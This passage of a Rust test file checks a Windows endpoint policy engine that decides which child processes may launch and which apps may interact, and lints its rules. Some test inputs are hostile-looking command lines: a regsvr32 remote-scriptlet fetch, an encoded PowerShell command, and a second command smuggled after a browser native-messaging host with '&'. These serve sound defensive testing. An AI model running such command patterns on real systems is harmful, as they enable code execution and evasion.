    let by_signer = ControlEntry::new(
        "deny-signed-tool",
        EntryAction::Deny,
        ImageMatch {
            publisher: Some("O=Example Corp*".to_owned()),
            product: Some("Remote*".to_owned()),
            ..ImageMatch::default()
        },
    );
    let p = ChildProcessPolicy::compile(&no_library(vec![by_hash, by_signer])).unwrap();
    let decide = |child: ImageFacts| {
        p.evaluate(&LaunchRequest {
            parent: img(r"C:\Windows\explorer.exe"),
            child,
            ..LaunchRequest::default()
        })
    };

    let mut f = img(r"C:\Tools\x.exe");
    assert!(!decide(f.clone()).blocks(), "unknown facts never match");
    f.sha256 = Some("ab".repeat(32));
    assert_eq!(decide(f.clone()).rule_id.as_deref(), Some("deny-hash"));
    f.sha256 = Some("cd".repeat(32));
    assert!(!decide(f.clone()).blocks());

    f.publisher = Some("O=Example Corp, C=AU".to_owned());
    assert!(!decide(f.clone()).blocks(), "product unknown");
    f.product = Some("remote desktop".to_owned());
    assert_eq!(
        decide(f.clone()).rule_id.as_deref(),
        Some("deny-signed-tool")
    );
    f.product = Some("Updater".to_owned());
    assert!(!decide(f.clone()).blocks());
    f.publisher = Some("O=Other".to_owned());
    f.product = Some("Remote".to_owned());
    assert!(!decide(f).blocks());
}

#[test]
fn user_match_by_sid_and_group() {
    let mut e = entry("deny-for-user", EntryAction::Deny, &["x.exe"]);
    e.user_match = Some(UserMatch {
        sids: vec!["S-1-5-21-1-2-3-1001".to_owned()],
        groups: vec!["S-1-5-32-545".to_owned()],
        elevated: Some(false),
        ..UserMatch::default()
    });
    let p = ChildProcessPolicy::compile(&no_library(vec![e])).unwrap();
    let mut req = launch(r"C:\Windows\explorer.exe", r"C:\x.exe", "x");
    req.user = UserContext {
        sid: Some("s-1-5-21-1-2-3-1001".to_owned()),
        groups: Some(vec!["S-1-1-0".to_owned(), "S-1-5-32-545".to_owned()]),
        is_elevated: Some(false),
        ..UserContext::default()
    };
    assert!(p.evaluate(&req).blocks());

    let mut other_sid = req.clone();
    other_sid.user.sid = Some("S-1-5-21-1-2-3-1002".to_owned());
    assert!(!p.evaluate(&other_sid).blocks());
    let mut no_group = req.clone();
    no_group.user.groups = Some(vec!["S-1-1-0".to_owned()]);
    assert!(!p.evaluate(&no_group).blocks());
    let mut unknown = req.clone();
    unknown.user.sid = None;
    unknown.user.groups = None;
    assert!(!p.evaluate(&unknown).blocks());
    req.user.is_elevated = Some(true);
    assert!(!p.evaluate(&req).blocks());

    // A user match with only `elevated` is not empty.
    assert!(
        !UserMatch {
            elevated: Some(true),
            ..UserMatch::default()
        }
        .is_empty()
    );
}

fn cmdline_policy(m: CmdlineMatch) -> ChildProcessPolicy {
    let mut e = entry("deny", EntryAction::Deny, &["*"]);
    e.cmdline_match = Some(m);
    ChildProcessPolicy::compile(&no_library(vec![e])).unwrap()
}

fn blocks_line(p: &ChildProcessPolicy, child: &str, line: &str) -> bool {
    p.evaluate(&launch(r"C:\Windows\explorer.exe", child, line))
        .blocks()
}

#[test]
fn cmdline_case_sensitive_contains_and_decoded_payload() {
    let tool = r"C:\Tools\tool.exe";
    let p = cmdline_policy(CmdlineMatch {
        contains: vec!["Write-Host".to_owned()],
        case_sensitive: true,
        ..CmdlineMatch::default()
    });
    assert!(blocks_line(&p, tool, "tool Write-Host"));
    assert!(!blocks_line(&p, tool, "tool write-host"));
    // "Write-Host Hello", UTF-16LE base64: found in the decoded payload.
    let enc = "powershell -enc VwByAGkAdABlAC0ASABvAHMAdAAgAEgAZQBsAGwAbwA=";
    assert!(blocks_line(&p, PS, enc));
    let lower = cmdline_policy(CmdlineMatch {
        contains: vec!["write-host".to_owned()],
        case_sensitive: true,
        ..CmdlineMatch::default()
    });
    assert!(!blocks_line(&lower, PS, enc));
}

#[test]
fn cmdline_not_contains() {
    let p = cmdline_policy(CmdlineMatch {
        not_contains: vec!["--safe-mode".to_owned()],
        ..CmdlineMatch::default()
    });
    let tool = r"C:\Tools\tool.exe";
    assert!(blocks_line(&p, tool, "tool --run"));
    assert!(!blocks_line(&p, tool, "tool --run --SAFE-MODE"));
}

#[test]
fn cmdline_args_in_order_case_sensitive() {
    let p = cmdline_policy(CmdlineMatch {
        args_in_order: vec!["/Run".to_owned(), "Fo?bar*".to_owned()],
        case_sensitive: true,
        ..CmdlineMatch::default()
    });
    let tool = r"C:\Tools\tool.exe";
    assert!(blocks_line(&p, tool, "tool -Run x Foobar.txt"));
    assert!(
        !blocks_line(&p, tool, "tool -run x Foobar.txt"),
        "switch case"
    );
    assert!(
        !blocks_line(&p, tool, "tool -Run x foobar.txt"),
        "literal case"
    );
    assert!(!blocks_line(&p, tool, "tool Foobar.txt -Run"), "order");
}

#[test]
fn present_switch_skips_bare_dashes() {
    let p = cmdline_policy(CmdlineMatch {
        present: vec!["f".to_owned()],
        ..CmdlineMatch::default()
    });
    let tool = r"C:\Tools\tool.exe";
    assert!(!blocks_line(&p, tool, "tool - out"));
    assert!(blocks_line(&p, tool, "tool - -f out"));
}

#[test]
fn cmdline_runs_none_of_alone() {
    let m = CmdlineMatch {
        runs_none_of: vec!["*.bat".to_owned()],
        ..CmdlineMatch::default()
    };
    assert!(!m.is_empty());
    // Named `cmd.exe`: a `*` child would also match the segment itself.
    let mut e = entry("deny-cmd-unless-batch", EntryAction::Deny, &["cmd.exe"]);
    e.cmdline_match = Some(m);
    let p = ChildProcessPolicy::compile(&no_library(vec![e])).unwrap();
    assert!(blocks_line(&p, CMD, "cmd /c whoami"));
    assert!(!blocks_line(&p, CMD, "cmd /c build.bat"));
    let absent_only = CmdlineMatch {
        absent: vec!["x".to_owned()],
        ..CmdlineMatch::default()
    };
    assert!(!absent_only.is_empty());
}

#[test]
fn app_interaction_target_command_line_and_default_deny() {
    let mut e = ControlEntry::new(
        "allow-browser-without-debugging",
        EntryAction::Allow,
        ImageMatch::names(["chrome.exe"]),
    );
    e.cmdline_match = Some(CmdlineMatch {
        not_contains: vec!["--remote-debugging-port".to_owned()],
        ..CmdlineMatch::default()
    });
    e.message = Some("ok".to_owned());
    let p = AppInteractionPolicy::compile(&AppInteractionSection {
        default: ListMode::DenyAllExcept,
        entries: vec![e],
    })
    .unwrap();
    let req = |line: Option<&str>| InteractionRequest {
        op: InteractionOp::SendInput,
        source: img(WORD),
        source_ancestors: Vec::new(),
        target: img(BROWSER),
        target_command_line: line.map(str::to_owned),
        user: UserContext::default(),
    };
    let ok = p.evaluate(&req(Some("chrome.exe --profile-directory=Default")));
    assert_eq!(ok.action, EntryAction::Allow);
    assert_eq!(
        ok.rule_id.as_deref(),
        Some("allow-browser-without-debugging")
    );
    assert_eq!(ok.message.as_deref(), Some("ok"));

    for line in [Some("chrome.exe --remote-debugging-port=9222"), None] {
        let d = p.evaluate(&req(line));
        assert!(d.blocks(), "{line:?}");
        assert_eq!(d.rule_id.as_deref(), Some("default"));
        assert_eq!(d.source, RuleSource::Default);
    }
}

#[test]
fn lint_broad_allow_any_parent_and_app_interaction_deny_all() {
    let w = lint_child_process(&ChildProcessSection {
        entries: vec![entry("allow-all", EntryAction::Allow, &["*"])],
        library: LibrarySelection {
            rules: BTreeMap::from([("office_to_script_hosts".to_owned(), RuleState::Audit)]),
            ..LibrarySelection::default()
        },
        ..ChildProcessSection::default()
    });
    assert_eq!(codes(&w), [LintCode::BroadAllowAnyParent]);
    assert_eq!(w[0].entry.as_deref(), Some("allow-all"));

    let w = lint_app_interaction(&AppInteractionSection {
        default: ListMode::DenyAllExcept,
        entries: vec![entry("deny-cmd", EntryAction::Deny, &["cmd.exe"])],
    });
    assert_eq!(codes(&w), [LintCode::DenyAllWithoutAllows]);
    assert_eq!(w[0].section, "app_interaction");
}

// --- Review regressions (#632) -------------------------------------------------

#[test]
fn disabled_mode_allows_audit_actions_too() {
    let audit = Decision {
        action: EntryAction::Audit,
        ..default_policy().evaluate(&launch(WORD, CMD, "cmd.exe /c whoami"))
    };
    assert_eq!(audit.effect(Mode::Disabled), Effect::Allowed);
    for mode in [Mode::Monitor, Mode::Audit, Mode::Learning, Mode::Enforce] {
        assert_eq!(audit.effect(mode), Effect::Audited, "{mode:?}");
    }
}

#[test]
fn brokered_launch_keeps_overrides_from_the_losing_lineage() {
    // The broker lineage (WMI) hits a library rule that a policy entry
    // overrides; the requester lineage hits nothing. Both are default
    // allows, and the override must survive on the result.
    let mut allow = entry("allow-wmi-ps", EntryAction::Allow, &["powershell.exe"]);
    allow.parent_match = Some(ImageMatch::names(["wmiprvse.exe"]));
    allow.overrides_library = vec!["wmi_to_script_hosts".to_owned()];
    let p = ChildProcessPolicy::compile(&ChildProcessSection {
        entries: vec![allow],
        ..library_only("wmi_to_script_hosts", RuleState::Enforce)
    })
    .unwrap();
    let mut req = launch(
        r"C:\Windows\System32\wbem\WmiPrvSE.exe",
        PS,
        "powershell -c x",
    );
    req.requester = Some(BrokeredRequester {
        broker: BrokerKind::Wmi,
        requester: img(r"C:\Tools\admin.exe"),
        ancestors: Vec::new(),
    });
    let d = p.evaluate(&req);
    assert!(!d.blocks(), "{d:?}");
    assert_eq!(d.overridden_library_rules, ["wmi_to_script_hosts"]);

    // Overridden on both lineages: listed once.
    let mut req2 = req.clone();
    if let Some(r) = req2.requester.as_mut() {
        r.requester = img(r"C:\Windows\System32\wbem\WmiPrvSE.exe");
    }
    assert_eq!(
        p.evaluate(&req2).overridden_library_rules,
        ["wmi_to_script_hosts"]
    );
}

#[test]
fn open_process_cmdline_conditions_see_the_target_command_line() {
    let mut allow = ControlEntry::new(
        "diag-read-in-diag-mode",
        EntryAction::Allow,
        ImageMatch::names(["service.exe"]),
    );
    allow.operations = vec![InteractionOp::VmRead];
    allow.cmdline_match = Some(CmdlineMatch {
        contains: vec!["--diagnostic".to_owned()],
        ..CmdlineMatch::default()
    });
    let p = AppInteractionPolicy::compile(&AppInteractionSection {
        default: ListMode::DenyAllExcept,
        entries: vec![allow],
    })
    .unwrap();
    let src = img(r"C:\Tools\diag.exe");
    let dst = img(r"C:\Program Files\Vendor\service.exe");
    let user = UserContext::default();
    let mk = |line: Option<&'static str>| OpenProcessRequest {
        mask: model::access::PROCESS_VM_READ,
        source: &src,
        source_ancestors: &[],
        target: &dst,
        target_command_line: line,
        user: &user,
    };
    let r = p.evaluate_open_process(&mk(Some("service.exe --diagnostic")), true);
    assert_eq!(r.granted_mask, model::access::PROCESS_VM_READ);
    assert_eq!(r.decisions[0].1.action, EntryAction::Allow);
    for line in [Some("service.exe --normal"), None] {
        let r = p.evaluate_open_process(&mk(line), true);
        assert_eq!(r.granted_mask, 0, "{line:?}");
    }
}

#[test]
fn pdf_updater_exception_needs_a_trusted_identity() {
    let reader = r"C:\Program Files\Reader\AcroRd32.exe";
    let p = default_policy();
    let updater = r"C:\Program Files\Common\armsvc.exe";
    let mut genuine = launch(reader, updater, "armsvc");
    genuine.child.publisher = Some("O=Example Corp".to_owned());
    genuine.child.user_writable = Some(false);
    assert!(!p.evaluate(&genuine).blocks(), "the signed updater");

    // A same-named image without a signature, or in a user-writable path,
    // or with unknown facts, is denied.
    let mut unsigned = genuine.clone();
    unsigned.child.publisher = None;
    assert!(p.evaluate(&unsigned).blocks());
    let mut dropped = launch(reader, r"C:\Users\a\AppData\Local\Temp\updater.exe", "x");
    dropped.child.publisher = Some("O=Anyone".to_owned());
    dropped.child.user_writable = Some(true);
    assert!(p.evaluate(&dropped).blocks());
    assert!(p.evaluate(&launch(reader, updater, "armsvc")).blocks());

    // Not an exception for any other parent.
    let mut other = genuine.clone();
    other.parent = img(WORD);
    assert!(!p.evaluate(&other).blocks());
}

#[test]
fn script_host_path_heuristic_yields_to_known_writability() {
    let p = default_policy();
    let mshta = r"C:\Windows\System32\mshta.exe";
    let child = r"C:\ProgramData\Vendor\agent.exe";
    // Unknown: the path heuristic applies.
    assert!(p.evaluate(&launch(mshta, child, "agent")).blocks());
    // Known protected: allowed.
    let mut req = launch(mshta, child, "agent");
    req.child.user_writable = Some(false);
    assert!(!p.evaluate(&req).blocks(), "ACL-protected ProgramData");
    // Known writable: denied whatever the path.
    req.child.user_writable = Some(true);
    assert!(p.evaluate(&req).blocks());
}

#[test]
fn image_paths_and_original_names_fold_unicode_case() {
    let mut e = ControlEntry::new(
        "deny-app",
        EntryAction::Deny,
        ImageMatch {
            paths: vec![r"C:\Äpp\tool.exe".to_owned()],
            ..ImageMatch::default()
        },
    );
    e.through_shell = false;
    let mut by_orig = ControlEntry::new(
        "deny-orig",
        EntryAction::Deny,
        ImageMatch {
            original_filenames: vec!["ÜBER.EXE".to_owned()],
            ..ImageMatch::default()
        },
    );
    by_orig.through_shell = false;
    let p = ChildProcessPolicy::compile(&no_library(vec![e, by_orig])).unwrap();
    for path in [r"C:\Äpp\tool.exe", r"c:/äpp/TOOL.exe"] {
        assert!(
            p.evaluate(&launch(r"C:\Windows\explorer.exe", path, "tool"))
                .blocks(),
            "{path}"
        );
    }
    let mut req = launch(r"C:\Windows\explorer.exe", r"C:\x\renamed.exe", "x");
    req.child.original_filename = Some("Über.exe".to_owned());
    assert!(p.evaluate(&req).blocks());
}

#[test]
fn case_sensitive_wildcards_keep_position_and_order() {
    let p = cmdline_policy(CmdlineMatch {
        args_in_order: vec!["A*B".to_owned()],
        case_sensitive: true,
        ..CmdlineMatch::default()
    });
    let tool = r"C:\Tools\tool.exe";
    assert!(blocks_line(&p, tool, "tool AxxB"));
    assert!(blocks_line(&p, tool, "tool AB"));
    assert!(!blocks_line(&p, tool, "tool aABb"), "A*B against aABb");
    assert!(!blocks_line(&p, tool, "tool BxA"));
    let q = cmdline_policy(CmdlineMatch {
        args_in_order: vec!["?b*".to_owned()],
        case_sensitive: true,
        ..CmdlineMatch::default()
    });
    assert!(blocks_line(&q, tool, "tool Xbyz"));
    assert!(!blocks_line(&q, tool, "tool XByz"));
    assert!(!blocks_line(&q, tool, "tool X"));
}

#[test]
fn present_and_absent_values_honour_case_sensitive() {
    let regsvr = r"C:\Windows\System32\regsvr32.exe";
    let cs = cmdline_policy(CmdlineMatch {
        present: vec!["i:HTTP*".to_owned()],
        case_sensitive: true,
        ..CmdlineMatch::default()
    });
    assert!(blocks_line(&cs, regsvr, "regsvr32 /i:HTTP://x/a.sct"));
    assert!(!blocks_line(&cs, regsvr, "regsvr32 /i:http://x/a.sct"));
    // The switch name stays folded.
    assert!(blocks_line(&cs, regsvr, "regsvr32 /I:HTTP://x/a.sct"));
    let ci = cmdline_policy(CmdlineMatch {
        present: vec!["i:HTTP*".to_owned()],
        ..CmdlineMatch::default()
    });
    assert!(blocks_line(&ci, regsvr, "regsvr32 /i:http://x/a.sct"));
    let absent = cmdline_policy(CmdlineMatch {
        contains: vec!["regsvr32".to_owned()],
        absent: vec!["n:Safe".to_owned()],
        case_sensitive: true,
        ..CmdlineMatch::default()
    });
    assert!(!blocks_line(&absent, regsvr, "regsvr32 /n:Safe"));
    assert!(blocks_line(&absent, regsvr, "regsvr32 /n:safe"));
}

#[test]
fn native_messaging_tail_after_quoted_host_is_seen() {
    let hidden = r#"cmd /d /c "C:\Program Files\Vendor\host.exe" a \\.\pipe\x.nativeMessaging & powershell -c whoami"#;
    let d = default_policy().evaluate(&launch(BROWSER, CMD, hidden));
    assert!(d.blocks(), "{d:?}");
}

#[test]
fn quoted_host_path_with_spaces_matches_by_name_through_shell() {
    let p = ChildProcessPolicy::compile(&no_library(vec![entry(
        "deny-tool",
        EntryAction::Deny,
        &["tool.exe"],
    )]))
    .unwrap();
    let d = p.evaluate(&launch(
        r"C:\Windows\explorer.exe",
        CMD,
        r#"cmd /c "C:\Program Files\Vendor\tool.exe" --x"#,
    ));
    assert!(d.blocks(), "{d:?}");
    assert_eq!(
        d.shell_segment.as_deref(),
        Some(r#""C:\Program Files\Vendor\tool.exe" --x"#)
    );
}

fn filler(n: usize) -> String {
    (0..n).map(|i| format!("echo {i} & ")).collect()
}

#[test]
fn unread_cmd_segments_fail_closed() {
    // A script host past the segment cap of a native-messaging line.
    let line = format!(
        r"cmd.exe /d /c host.exe < \\.\pipe\chrome.nativeMessaging.in.1 & {}powershell -c whoami",
        filler(normalize::MAX_SEGMENTS)
    );
    // The exception's `runs_none_of` cannot hold, so the browser rule's
    // match on the `cmd` child stands.
    let d = default_policy().evaluate(&launch(BROWSER, CMD, &line));
    assert!(d.blocks(), "{d:?}");

    // A names-only through-shell deny matches unread segments; a
    // command-line test cannot, the line being unknown.
    let p = ChildProcessPolicy::compile(&no_library(vec![entry(
        "deny-ps",
        EntryAction::Deny,
        &["powershell.exe"],
    )]))
    .unwrap();
    let line = format!("cmd /c {}powershell -c x", filler(normalize::MAX_SEGMENTS));
    let d = p.evaluate(&launch(r"C:\Windows\explorer.exe", CMD, &line));
    assert!(d.blocks());
    assert_eq!(d.shell_segment.as_deref(), Some(UNREAD_SHELL_SEGMENT));
    let mut with_cmd = entry("deny-ps-cmd", EntryAction::Deny, &["powershell.exe"]);
    with_cmd.cmdline_match = Some(CmdlineMatch {
        contains: vec!["-c".to_owned()],
        ..CmdlineMatch::default()
    });
    let q = ChildProcessPolicy::compile(&no_library(vec![with_cmd])).unwrap();
    assert!(
        !q.evaluate(&launch(r"C:\Windows\explorer.exe", CMD, &line))
            .blocks()
    );

    // Within the cap nothing changes.
    let short = format!("cmd /c {}notepad", filler(3));
    assert!(
        !p.evaluate(&launch(r"C:\Windows\explorer.exe", CMD, &short))
            .blocks()
    );
}

#[test]
fn unread_nested_cmd_fails_closed() {
    let mut line = "powershell -c x".to_owned();
    for _ in 0..=normalize::MAX_NESTING {
        line = format!("cmd /c {line}");
    }
    let p = ChildProcessPolicy::compile(&no_library(vec![entry(
        "deny-ps",
        EntryAction::Deny,
        &["powershell.exe"],
    )]))
    .unwrap();
    let d = p.evaluate(&launch(r"C:\Windows\explorer.exe", CMD, &line));
    assert!(d.blocks(), "{d:?}");
}

#[test]
fn lint_shadowed_allow_with_overrides_says_the_overrides_apply() {
    let mut first = entry("allow-all", EntryAction::Allow, &["*"]);
    first.priority = 1;
    let mut over = entry("allow-ps", EntryAction::Allow, &["powershell.exe"]);
    over.overrides_library = vec!["office_to_script_hosts".to_owned()];
    let plain = entry("deny-cmd", EntryAction::Deny, &["cmd.exe"]);
    let w = lint_child_process(&ChildProcessSection {
        entries: vec![first, over, plain],
        ..ChildProcessSection::default()
    });
    let shadowed: Vec<&LintWarning> = w.iter().filter(|w| w.code == LintCode::Shadowed).collect();
    assert_eq!(shadowed.len(), 2, "{w:?}");
    let over_w = shadowed
        .iter()
        .find(|w| w.entry.as_deref() == Some("allow-ps"))
        .unwrap();
    assert!(
        over_w.message.contains("action never applies"),
        "{over_w:?}"
    );
    assert!(over_w.message.contains("office_to_script_hosts"));
    assert!(over_w.message.contains("still apply"));
    let plain_w = shadowed
        .iter()
        .find(|w| w.entry.as_deref() == Some("deny-cmd"))
        .unwrap();
    assert!(plain_w.message.contains("never matches"), "{plain_w:?}");
}

#[test]
fn lint_deny_all_counts_audit_entries() {
    let audit = entry("audit-diag", EntryAction::Audit, &["diag.exe"]);
    let section = ChildProcessSection {
        default: ListMode::DenyAllExcept,
        entries: vec![audit.clone()],
        ..ChildProcessSection::default()
    };
    assert!(!codes(&lint_child_process(&section)).contains(&LintCode::DenyAllWithoutAllows));
    let app = AppInteractionSection {
        default: ListMode::DenyAllExcept,
        entries: vec![audit],
    };
    assert!(!codes(&lint_app_interaction(&app)).contains(&LintCode::DenyAllWithoutAllows));
    // A disabled audit entry still leaves nothing permitted.
    let mut off = entry("audit-off", EntryAction::Audit, &["diag.exe"]);
    off.enabled = false;
    let app = AppInteractionSection {
        default: ListMode::DenyAllExcept,
        entries: vec![off],
    };
    assert!(codes(&lint_app_interaction(&app)).contains(&LintCode::DenyAllWithoutAllows));
}

#[test]
fn lint_reports_rules_the_library_default_turns_off() {
    let section = ChildProcessSection {
        library: LibrarySelection {
            default_state: Some(RuleState::Off),
            rules: BTreeMap::from([("office_to_script_hosts".to_owned(), RuleState::Enforce)]),
            ..LibrarySelection::default()
        },
        ..ChildProcessSection::default()
    };
    let w = lint_child_process(&section);
    let off: Vec<&str> = w
        .iter()
        .filter(|w| w.code == LintCode::LibraryRuleOff)
        .filter_map(|w| w.entry.as_deref())
        .collect();
    let expected: Vec<&str> = library_rules()
        .iter()
        .filter(|r| r.id != "office_to_script_hosts" && !r.ism.is_empty())
        .map(|r| r.id)
        .collect();
    assert_eq!(off, expected);
    assert!(
        w.iter()
            .filter(|w| w.code == LintCode::LibraryRuleOff)
            .all(|w| w.message.contains("default_state")),
        "{w:?}"
    );
    // An explicit off says nothing about the default.
    let w = lint_child_process(&library_only("pdf_reader_children", RuleState::Off));
    let pdf = w
        .iter()
        .find(|w| w.entry.as_deref() == Some("pdf_reader_children"))
        .unwrap();
    assert_eq!(pdf.message, "library rule `pdf_reader_children` is off");
}
